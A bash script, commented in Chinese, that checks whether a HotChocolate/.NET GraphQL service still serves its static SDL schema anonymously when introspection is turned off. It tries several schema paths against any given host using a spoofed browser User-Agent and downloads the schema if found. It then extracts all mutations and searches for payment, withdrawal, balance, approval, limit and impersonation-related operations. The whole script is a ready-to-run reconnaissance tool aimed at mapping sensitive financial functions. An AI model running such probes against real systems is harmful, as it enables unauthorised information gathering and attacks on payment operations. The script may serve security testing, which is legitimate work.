#!/usr/bin/env bash
# HotChocolate / .NET GraphQL：introspection 关闭时仍匿名下载静态 SDL
# 用法: bash hc_sdl_leak.sh https://<HOST> [outdir]
set -u
HOST="${1:?usage: $0 https://<HOST> [outdir]}"
OUT="${2:-.}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
mkdir -p "$OUT"

echo "== 1) introspection 基线（预期被关，HC0046 之类）=="
curl -sS -m 25 -o "${OUT}/intros.json" -w 'introspection: %{http_code} %{size_download}B\n' \
  "$HOST/graphql" \
  -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' \
  --data '{"query":"{__schema{queryType{name}}}","id":"1"}'
head -c 400 "${OUT}/intros.json"; echo

echo "== 2) 静态 SDL 文件（主判据）=="
for p in /graphql/schema.graphql /graphql/schema /graphql/sdl /graphql/schema.gql /v1/graphql/schema.graphql; do
  code=$(curl -sS -m 40 -o "${OUT}/sdl.tmp" -D "${OUT}/hdr.tmp" -w '%{http_code}' \
    "$HOST$p" -H "User-Agent: $UA")
  ct=$(grep -i '^content-type:' "${OUT}/hdr.tmp" | tr -d '\r' | head -1)
  size=$(wc -c < "${OUT}/sdl.tmp" | tr -d ' ')
  echo "$p -> $code  $ct  ${size}B"
  if [ "$code" = "200" ] && grep -qE 'type[[:space:]]+Mutation|schema[[:space:]]*\{' "${OUT}/sdl.tmp"; then
    cp "${OUT}/sdl.tmp" "${OUT}/schema.graphql"
    echo "[+] HIT: $HOST$p  (${size}B) -> ${OUT}/schema.graphql"
    break
  fi
done

[ -f "${OUT}/schema.graphql" ] || { echo "[-] 未命中（检查路径前缀 / CDN UA 白名单 / 是否被下线）"; exit 1; }

echo "== 3) 对照：随机文件名应 404 =="
curl -sS -m 20 -o /dev/null -w 'control: %{http_code}\n' \
  "$HOST/graphql/zz$(date +%s).graphql" -H "User-Agent: $UA"

echo "== 4) 字典提取 =="
S="${OUT}/schema.graphql"
echo "-- 类型数:"; grep -cE '^[[:space:]]*(type|input|interface|enum)[[:space:]]' "$S"
echo "-- 全部 mutation 名:"
awk '/^type[[:space:]]+Mutation/,/^}/' "$S" \
  | grep -oE '^[[:space:]]{2,}[A-Za-z_][A-Za-z0-9_]*' | tr -d ' ' | sort -u | tee "${OUT}/mutations.txt" | head -50
echo "-- mutation 总数: $(wc -l < "${OUT}/mutations.txt")"
echo "-- 资金/结算相关:"
grep -niE 'withdraw|deposit|payment|payout|credit|debit|balance|refund|approve|reject|settle|reconcil' "$S" \
  | head -60 | tee "${OUT}/money-lines.txt"
echo "-- 枚举/限额/审批线索:"
grep -niE 'enum |limit|threshold|idempot|two-eyes|four-eyes|approval|act_as' "$S" | head -40
